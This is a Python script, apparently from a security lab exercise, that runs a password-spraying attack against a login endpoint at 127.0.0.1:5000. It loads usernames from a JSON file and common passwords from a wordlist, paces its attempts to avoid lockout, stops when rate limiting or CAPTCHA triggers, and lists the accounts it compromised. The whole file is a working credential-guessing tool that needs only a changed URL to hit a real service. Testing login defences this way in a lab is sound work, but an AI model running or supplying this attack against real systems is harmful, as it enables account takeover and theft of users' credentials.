"""
Password Spraying Attack Script
--------------------------------
Attempts a small set of common passwords
across many users to avoid lockout and rate limit.
"""

import requests
import time
import sys
import json

sys.stdout.reconfigure(encoding="utf-8")

SERVER_URL = "http://127.0.0.1:5000/login"

USERS_FILE = "users.json"
SPRAY_PASSWORD_FILE = "wordlists/spray_common.txt"

DELAY_BETWEEN_ATTEMPTS = 1.0
MAX_TOTAL_ATTEMPTS = 200

# טעינת משתמשים מה־JSON
with open(USERS_FILE, "r", encoding="utf-8") as f:
    USERS = [u["username"] for u in json.load(f)]

COMPROMISED_USERS = []

def password_spray():
    print("Starting Password Spraying Attack")
    print(f"Users count: {len(USERS)}")
    print(f"Password list: {SPRAY_PASSWORD_FILE}")
    print("-" * 40)

    attempts = 0
    start_time = time.time()

    with open(SPRAY_PASSWORD_FILE, "r", encoding="utf-8") as f:
        passwords = [line.strip() for line in f if line.strip()]

    for password in passwords:
        print(f"\nTrying password: {password}")
        print("-" * 30)

        for username in USERS:
            if attempts >= MAX_TOTAL_ATTEMPTS:
                print("Reached max attempts, stopping.")
                break

            attempts += 1
            print(f"[{attempts}] {username}:{password}")

            response = requests.post(
                SERVER_URL,
                json={"username": username, "password": password}
            )

            # Rate limit
            if response.status_code == 429:
                print("Rate limit reached – stopping attack.")
                return

            try:
                data = response.json()
            except ValueError:
                print("Invalid server response")
                continue

            # CAPTCHA
            if data.get("captcha_required"):
                print("CAPTCHA triggered – attack detected.")
                return

            # הצלחה
            if data.get("success") is True:
                print(f"[+] SUCCESS: {username} compromised with password '{password}'")
                COMPROMISED_USERS.append((username, password))
                continue

            # TOTP
            if data.get("totp_required"):
                print(f"[!] Password correct for {username}, but TOTP blocked login.")
                continue

            time.sleep(DELAY_BETWEEN_ATTEMPTS)

    elapsed = time.time() - start_time
    print("\n" + "=" * 40)
    print("Password spraying finished.")
    print(f"Total attempts: {attempts}")
    print(f"Time elapsed: {elapsed:.2f}s")

    if COMPROMISED_USERS:
        print("\nCompromised accounts:")
        for u, p in COMPROMISED_USERS:
            print(f" - {u}: {p}")
    else:
        print("\nNo accounts compromised.")

if __name__ == "__main__":
    password_spray()